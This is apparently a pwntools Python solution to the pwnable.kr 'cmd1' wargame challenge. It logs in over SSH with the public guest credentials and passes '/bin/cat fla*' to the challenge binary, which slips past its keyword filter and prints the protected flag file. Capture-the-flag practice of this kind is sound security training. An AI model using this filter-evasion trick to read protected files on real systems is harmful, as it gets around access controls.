from pwn import *


def main():
    server = ssh(user="cmd1", host="pwnable.kr", port=2222, password="guest")
    if not server.connected():
        return

    proc = server.process(
        argv=["./cmd1", "/bin/cat fla*"], executable="./cmd1")
    lines = proc.recvall().strip().split(b"\n")
    flag = lines[-1]
    print(flag)

    server.close()


if __name__ == "__main__":
    main()
